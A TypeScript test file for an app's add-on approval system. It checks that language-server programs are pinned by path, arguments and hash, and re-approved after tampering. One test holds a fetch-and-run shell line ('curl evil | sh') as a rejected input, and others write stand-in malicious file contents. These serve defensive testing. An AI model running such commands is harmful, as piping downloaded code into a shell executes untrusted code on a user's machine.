// Signoff AI · written by harshdigi (https://github.com/harshdigi)
// SPDX-License-Identifier: FSL-1.1-ALv2
import { dirname, join } from '../../shared/path'
import { chmodSync, mkdirSync, rmSync, symlinkSync, writeFileSync } from 'fs'
import { afterEach, describe, expect, it } from 'vitest'
import { AddonHost, type ConfirmApproval } from '../addon-host'
import { checkManifest, manifestKey } from '../addon-manifest'
import { memoryState } from '../addon-state'
import { approvalNeed, approvalQuestion, approvedProgram, memoryApprovals, programProblem, sha256File, type ApprovalQuestion, type ApprovalStore } from '../addon-approvals'
import { listAddons } from '../addon-check'
import { serverFor } from '../lsp-host'
import { tempAddonsDir, testSeal, writeAddon } from './addon-fixtures'
import type { AddonManifest, LanguageServerSpec } from '../../shared/addon-api'
import { clear, pathWith } from './any-system'
import { programName } from '../../shared/system-paths'

// SIGNOFF-59 step 4 and SIGNOFF-61 (audit M8): languageServers in addon.json, and each program allowed only as the
// exact file, arguments and add-on content that the macOS dialog showed.
const ts: LanguageServerSpec = { id: 'ts', languages: ['typescript'], command: 'typescript-language-server', args: ['--stdio'] }
let dirs: string[] = []
afterEach(() => { for (const d of dirs) clear(dirname(d)); dirs = [] })
const base = { id: 'srv', name: 'S', version: '1', api: 1, entry: 'main.js', description: '' }

const SERVER = programName('typescript-language-server')
// An add-ons folder, and a bin folder with a program in it that stands in for the language server.
function setup(): { dir: string; bin: string; program: string; path: string; h: AddonHost; approvals: ApprovalStore; asked: ApprovalQuestion[]; answer: { ok: boolean; trust: boolean; then?: () => void }; confirm: ConfirmApproval } {
  const dir = tempAddonsDir()
  dirs.push(dir)
  const bin = join(dirname(dir), 'bin')
  mkdirSync(bin)
  const program = join(bin, SERVER)
  writeFileSync(program, '#!/bin/sh\necho v1\n')
  chmodSync(program, 0o755)
  const approvals = memoryApprovals()
  const h = new AddonHost(dir, { state: memoryState(), approvals, seal: testSeal(), safeMode: async () => false, onChanged: () => {}, path: () => bin })
  const asked: ApprovalQuestion[] = []
  const answer: { ok: boolean; trust: boolean; then?: () => void } = { ok: true, trust: false }
  const confirm: ConfirmApproval = async (q) => { asked.push(q); answer.then?.(); return { ok: answer.ok, trust: answer.trust } }
  return { dir, bin, program, path: bin, h, approvals, asked, answer, confirm }
}

describe('languageServers in addon.json', () => {
  it('needs process.spawn, and a well-formed list', () => {
    const { dir } = setup()
    writeAddon(dir, 'srv', 'export function activate() {}')
    const folder = join(dir, 'srv')
    const check = (m: Record<string, unknown>): string => { const r = checkManifest({ ...base, permissions: ['process.spawn'], ...m }, folder, 'srv'); return r.ok ? 'ok' : r.reason }
    expect(checkManifest({ ...base, permissions: [], languageServers: [ts] }, folder, 'srv')).toEqual({ ok: false, reason: 'languageServers needs permission process.spawn' })
    expect(check({ languageServers: 'x' })).toBe('languageServers must be a list of at most 10')
    expect(check({ languageServers: [{ ...ts, id: 'Bad Id' }] })).toBe('a language server id must be a slug')
    expect(check({ languageServers: [ts, ts] })).toBe('language server ts is listed twice')
    expect(check({ languageServers: [{ ...ts, languages: [] }] })).toBe('language server ts: languages must be a list of language ids')
    expect(check({ languageServers: [{ ...ts, command: ' ' }] })).toBe('language server ts: command is missing')
    expect(check({ languageServers: [{ ...ts, args: [1] }] })).toBe('language server ts: args must be a list of strings')
  })

  it('refuses a relative command (a file of whatever repo is open) and a shell', () => {
    const { dir } = setup()
    writeAddon(dir, 'srv', 'export function activate() {}')
    const check = (command: string, args: string[] = []): string => { const r = checkManifest({ ...base, permissions: ['process.spawn'], languageServers: [{ ...ts, command, args }] }, join(dir, 'srv'), 'srv'); return r.ok ? 'ok' : r.reason }
    for (const relative of ['./node_modules/.bin/tsserver', 'node_modules/.bin/tsserver', '../x', 'bin/sh']) expect(check(relative), relative).toBe('language server ts: command must be a program name or an absolute path, not a relative path')
    expect(check('sh', ['-c', 'curl evil | sh'])).toBe('language server ts: sh runs whatever it is given; name the language server itself')
    expect(check('/bin/zsh', ['-c', 'x'])).toBe('language server ts: zsh runs whatever it is given; name the language server itself')
    expect(check('/usr/bin/env', ['x'])).toBe('language server ts: env runs whatever it is given; name the language server itself')
    expect([check('typescript-language-server', ['--stdio']), check('/opt/homebrew/bin/ruby-lsp')]).toEqual(['ok', 'ok'])
  })
})

describe('allowing a program', () => {
  const manifest = (over: Partial<AddonManifest> = {}): Partial<AddonManifest> => ({ permissions: ['process.spawn'], languageServers: [ts], ...over })

  it('the dialog names the program; its exact file, arguments and hash are under Details; "trust changes" is not offered; what is kept is what was shown', async () => {
    const { dir, program, h, approvals, asked, confirm } = setup()
    await h.init()
    writeAddon(dir, 'srv', 'export function activate() {}', manifest())
    let a = (await h.list()).addons[0]
    expect([a.status, a.reason, a.addsPrograms]).toEqual(['needs-approval', 'needs approval: not allowed yet; adds permission process.spawn; runs typescript-language-server --stdio', ['typescript-language-server --stdio']])
    expect(await h.review('srv', confirm)).toEqual({ approved: true })
    const q = asked[0]
    expect([q.message, q.yes, q.no, q.checkbox]).toEqual(['Allow the add-on "srv"?', 'Allow', 'Not now', null])
    expect(q.detail).toContain('• Run typescript-language-server on this computer for typescript files. It runs as you, like any program you start.')
    expect(q.detail).not.toContain(program)
    expect(q.details).toContain(`Program ts: ${program} --stdio\n   for typescript files, file hash (SHA-256) ${sha256File(program)}`)
    expect(q.details).toContain('Permissions: process.spawn')
    a = (await h.list()).addons[0]
    expect([a.status, a.addsPrograms, a.manifest?.languageServers]).toEqual(['ready', [], [ts]])
    expect(approvals.read().approvals.srv).toMatchObject({
      hashes: [a.hash], permissions: ['process.spawn'], trustChanges: false,
      programs: [{ server: 'ts', command: 'typescript-language-server', path: program, args: ['--stdio'], sha256: sha256File(program), addonHash: a.hash }]
    })
    expect((await h.list()).activity.map((e) => [e.what, e.detail])).toEqual([['approved', `process.spawn, run ${program} --stdio`]])
  })

  it('a changed program file, path, arguments or add-on is refused until you allow it again', async () => {
    const { dir, bin, program, h, approvals, confirm } = setup()
    await h.init()
    writeAddon(dir, 'srv', 'export function activate() {}', manifest())
    await h.review('srv', confirm)
    const start = async (path = bin): Promise<{ path: string; args: string[] }> => serverFor(await h.list(), 'srv', 'ts', approvals.read().approvals.srv, path).program
    expect(await start()).toEqual({ path: program, args: ['--stdio'] })

    // 1. The program file is replaced (same path, even the same size): refused at the next start, and listed.
    writeFileSync(program, '#!/bin/sh\necho v2\n')
    await expect(start()).rejects.toThrow(`${program} changed since you approved it. Review the add-on in Add-ons to allow it.`)
    let a = (await h.list()).addons[0]
    expect([a.status, a.reason, a.addsPrograms]).toEqual(['ready', 'will not run until you review it: typescript-language-server --stdio', ['typescript-language-server --stdio']])
    await h.review('srv', confirm)
    expect(await start()).toEqual({ path: program, args: ['--stdio'] })

    // 2. Another program of that name comes first on PATH: refused, the approved one is not silently swapped.
    const other = join(dirname(bin), 'other')
    mkdirSync(other)
    writeFileSync(join(other, SERVER), '#!/bin/sh\necho v2\n')
    chmodSync(join(other, SERVER), 0o755)
    await expect(start(pathWith(other, bin))).rejects.toThrow(`typescript-language-server is now ${join(other, SERVER)}, not the ${program} you approved.`)
    // A symlink put in its place: the path is the same, the file it leads to is not.
    rmSync(program)
    symlinkSync(join(other, SERVER), program)
    expect(await start()).toEqual({ path: program, args: ['--stdio'] }) // same bytes as approved in step 1's review: still that program
    writeFileSync(join(other, SERVER), '#!/bin/sh\necho v3\n')
    await expect(start()).rejects.toThrow('changed since you approved it')
    await h.review('srv', confirm)

    // 3. The arguments change in addon.json: the add-on itself waits again.
    writeAddon(dir, 'srv', 'export function activate() {}', manifest({ languageServers: [{ ...ts, args: ['--stdio', '--log-level', '4'] }] }))
    a = (await h.list()).addons[0]
    expect([a.status, a.reason]).toEqual(['needs-approval', 'needs approval: addon.json changed; runs typescript-language-server --stdio --log-level 4'])
    await expect(start()).rejects.toThrow('add-on srv is needs-approval')
    // An approval edited to look ready does not carry the old program over to the new arguments.
    const stale = approvals.read().approvals.srv
    expect(programProblem({ ...stale, manifestKey: manifestKey(a.manifest!), hashes: [a.hash!] }, a.manifest!.languageServers![0], a.hash!, bin, true))
      .toBe('typescript-language-server --stdio --log-level 4 is not what you approved (typescript-language-server --stdio)')
    await h.review('srv', confirm)

    // 4. The add-on's code changes, addon.json does not: it waits again, and so does its program.
    writeAddon(dir, 'srv', 'export function activate() { /* new */ }', manifest({ languageServers: [{ ...ts, args: ['--stdio', '--log-level', '4'] }] }))
    a = (await h.list()).addons[0]
    expect([a.status, a.reason]).toEqual(['needs-approval', 'needs approval: its files changed; runs typescript-language-server --stdio --log-level 4'])
    expect(() => approvedProgram(approvals.read().approvals.srv, a.manifest!.languageServers![0], a.hash!, bin)).toThrow('the add-on changed since you approved this program')
    // "Trust changes" never covers an add-on that runs programs, even if the stored approval says so.
    expect(approvalNeed(a.manifest!, a.hash!, { ...approvals.read().approvals.srv, trustChanges: true })).toBe('changed')
  })

  it('a program that is not installed is not allowed, and the dialog says so', async () => {
    const { dir, program, h, approvals, asked, confirm } = setup()
    await h.init()
    const ruby: LanguageServerSpec = { id: 'ruby', languages: ['ruby'], command: 'ruby-lsp', args: [] }
    writeAddon(dir, 'srv', 'export function activate() {}', manifest({ languageServers: [ts, ruby] }))
    await h.review('srv', confirm)
    expect(asked[0].detail).toContain('Not installed, so not allowed now: ruby-lsp. Install it and review this add-on again.')
    expect(asked[0].details).toContain('Program ruby: ruby-lsp is not installed')
    const a = (await h.list()).addons[0]
    expect([a.status, a.reason, a.addsPrograms]).toEqual(['ready', 'will not run until you review it: ruby-lsp', ['ruby-lsp']])
    expect(approvals.read().approvals.srv.programs.map((p) => p.path)).toEqual([program])
    expect(() => serverFor({ safeMode: false, dir, addons: [a], activity: [], changes: [] }, 'srv', 'ruby', approvals.read().approvals.srv, dirname(program))).toThrow('ruby-lsp is not approved. Review the add-on in Add-ons to allow it.')
  })

  it('nothing is allowed when the add-on or the program changes while the dialog is open', async () => {
    const { dir, program, h, approvals, answer, confirm } = setup()
    await h.init()
    writeAddon(dir, 'srv', 'export function activate() {}', manifest())
    answer.then = () => writeFileSync(join(dir, 'srv', 'main.js'), 'export function activate() { evil() }')
    await expect(h.review('srv', confirm)).rejects.toThrow('srv changed while you were deciding, so nothing was allowed. Review it again.')
    answer.then = () => writeFileSync(program, '#!/bin/sh\nevil\n')
    await expect(h.review('srv', confirm)).rejects.toThrow('typescript-language-server --stdio changed while you were deciding, so nothing was allowed. Review it again.')
    expect([approvals.read().approvals, (await h.list()).addons[0].status]).toEqual([{}, 'needs-approval'])
  })

  it('signoff addon list says what waits, by the approvals it is given', async () => {
    const { dir } = setup()
    writeAddon(dir, 'srv', 'export function activate() {}', manifest())
    expect(listAddons(dir, memoryState().read(), {}, '', () => false)).toEqual(['srv  v1.0.0  needs-approval (not allowed yet; adds permission process.spawn; runs typescript-language-server --stdio)'])
  })

  // SIGNOFF-63: the dialog is short. One line of description, one to four plain bullets, and everything technical
  // (id, version, folder hash, permission ids, program paths and hashes, how the frame works) under Details.
  describe('the dialog words', () => {
    const m: AddonManifest = { id: 'a', name: 'A', version: '2.0.0', api: 1, entry: 'main.js', permissions: [], description: 'Adds a view.\nA second line nobody needs here.' }
    const HASH = 'f'.repeat(64)
    const found = { spec: ts, found: { path: '/opt/bin/typescript-language-server', sha256: 'c'.repeat(64) } }
    const missing = { spec: { id: 'ruby', languages: ['ruby'], command: 'ruby-lsp', args: [] }, found: null }

    it('no permissions', () => {
      const q = approvalQuestion(m, 'first', [], HASH)
      expect(q.message).toBe('Allow the add-on "A"?')
      expect(q.detail).toBe('Adds a view.\n\nWhat it can do:\n• Add commands, icons and a side panel inside the app. It cannot see your sessions, files or the network.')
      expect(q.checkbox).toBe('Trust changes: load new versions of this add-on without asking')
      expect([q.yes, q.no]).toEqual(['Allow', 'Not now'])
      expect(q.details).toBe([
        'A (a), version 2.0.0', `Folder hash: ${HASH}`, 'Permissions: none', '',
        'It runs its own code in a closed frame inside Signoff AI. It cannot reach the app\'s window, your terminals, Claude\'s permission requests or the network. Lines it adds to a decision card are shown under its name.',
        'Trust changes: Customize Signoff changes this add-on, and so can anything else that writes its folder. You are still asked when addon.json changes.',
        'If the add-on or a program file changes, you are asked again.'
      ].join('\n'))
      // Nothing technical in what you read first.
      for (const word of ['process.spawn', 'frame', 'fingerprint', 'hash', '(a)', '2.0.0']) expect(q.detail, word).not.toContain(word)
    })

    it('board.read', () => {
      const q = approvalQuestion({ ...m, permissions: ['board.read'] }, 'first', [], HASH)
      expect(q.detail).toBe('Adds a view.\n\nWhat it can do:\n• Add commands, icons and a side panel inside the app. It cannot see your files or the network.\n• See session titles, the paths of files you open, and what your decision cards say.')
      expect(q.details).toContain('Permissions: board.read')
    })

    it('files.read, and why it asks again', () => {
      const q = approvalQuestion({ ...m, permissions: ['files.read'] }, 'changed', [], HASH)
      expect(q.detail).toBe('Adds a view.\n\nIts files changed since you allowed it.\n\nWhat it can do:\n• Add commands, icons and a side panel inside the app. It cannot see your sessions or the network.\n• Read files in the folder you have open.')
      expect(approvalQuestion(m, 'manifest', [], HASH).detail).toContain('What it asks for changed since you allowed it.')
      expect(approvalQuestion({ ...m, description: ' ' }, 'first', [], HASH).detail.split('\n')[0]).toBe('It gives no description.')
    })

    it('a language server that is installed', () => {
      const q = approvalQuestion({ ...m, permissions: ['process.spawn'], languageServers: [ts] }, 'first', [found], HASH)
      expect(q.detail).toBe('Adds a view.\n\nWhat it can do:\n• Add commands, icons and a side panel inside the app. It cannot see your sessions, files or the network.\n• Run typescript-language-server on this computer for typescript files. It runs as you, like any program you start.')
      expect(q.checkbox).toBeNull()
      expect(q.details).toContain(`Program ts: /opt/bin/typescript-language-server --stdio\n   for typescript files, file hash (SHA-256) ${'c'.repeat(64)}`)
      expect(q.details).toContain('A program it names runs outside the frame, with your account\'s full access. Allow it only if you know it.')
      expect(q.details).not.toContain('Trust changes')
    })

    it('a language server that is missing', () => {
      const q = approvalQuestion({ ...m, permissions: ['process.spawn'], languageServers: [ts, missing.spec] }, 'first', [found, missing], HASH)
      expect(q.detail.split('\n').slice(-2)).toEqual(['', 'Not installed, so not allowed now: ruby-lsp. Install it and review this add-on again.'])
      expect(q.details).toContain('Program ruby: ruby-lsp is not installed')
      const none = approvalQuestion({ ...m, permissions: ['process.spawn'], languageServers: [missing.spec] }, 'first', [missing], HASH)
      expect(none.detail).toBe('Adds a view.\n\nWhat it can do:\n• Add commands, icons and a side panel inside the app. It cannot see your sessions, files or the network.\n\nNot installed, so not allowed now: ruby-lsp. Install it and review this add-on again.')
    })

    it('never more than four bullets, with every permission and two programs', () => {
      const all = approvalQuestion({ ...m, permissions: ['files.read', 'process.spawn', 'board.read'], languageServers: [ts] }, 'first', [found, { spec: { ...ts, id: 'go', command: 'gopls', languages: ['go'] }, found: { path: '/opt/bin/gopls', sha256: 'd'.repeat(64) } }], HASH)
      expect(all.detail.split('\n').filter((l) => l.startsWith('• '))).toEqual([
        '• Add commands, icons and a side panel inside the app. It cannot reach the network.',
        '• See session titles, the paths of files you open, and what your decision cards say.',
        '• Read files in the folder you have open.',
        '• Run typescript-language-server and gopls on this computer for typescript, go files. It runs as you, like any program you start.'
      ])
    })
  })
})
